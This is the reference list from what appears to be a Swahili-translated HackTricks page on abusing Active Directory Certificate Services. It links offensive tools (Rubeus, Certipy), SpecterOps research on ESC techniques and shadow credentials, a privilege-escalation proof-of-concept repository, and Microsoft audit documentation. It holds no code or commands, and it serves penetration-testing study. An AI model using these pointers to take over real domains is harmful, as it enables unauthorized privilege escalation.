- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps – Imenunuliwa ikiwa Tayari: Kutumia Vibaya Huduma za Cheti za Active Directory](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak – Certipy 4.0: ESC9, ESC10, kiolesura cha picha cha BloodHound, mbinu mpya za uthibitishaji na maombi, na mengineyo](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps – Sifa za Kivuli: Kutumia Vibaya Ulinganishaji wa Akaunti kwa Uaminifu wa Ufunguo ili Kuteka Akaunti](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy – Hadithi ya Matumizi (Mabaya) ya Ufunguo Ulioboreshwa](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security – Kuelekeza upya kwa Huduma za Cheti za AD kupitia RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo – ESC12: Ufikiaji wa ganda kwa CA ya ADCS kwa kutumia YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps – Mbinu ya Kutumia Vibaya ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps – Mbinu ya Kutumia Vibaya ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki ya Certipy – Upandishaji wa Mapendeleo (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec – EKUwu: Si ESC nyingine tu ya AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5 – AD CS ESC16: Usanidi Mbaya na Unyonyaji](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark – Kuangazia Upya “Delegate 2 Thyself”](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai – PoC ya usajili wa IIS AD CS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux – Kupandisha Mapendeleo kutoka IIS AppPool kupitia Mwisho wa RPC wa AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft – Utambulisho wa Application Pool](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft – ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Vipimo Vilivyo Wazi vya Microsoft – S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL – amri ya pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Huduma za Ukaguzi wa Uthibitishaji](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Tukio la 4768: Tiketi ya uthibitishaji ya Kerberos iliombwa](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Tukio la 4769: Tiketi ya huduma ya Kerberos iliombwa](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – zana ya kutumia vibaya AD CS kupitia PowerShell](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
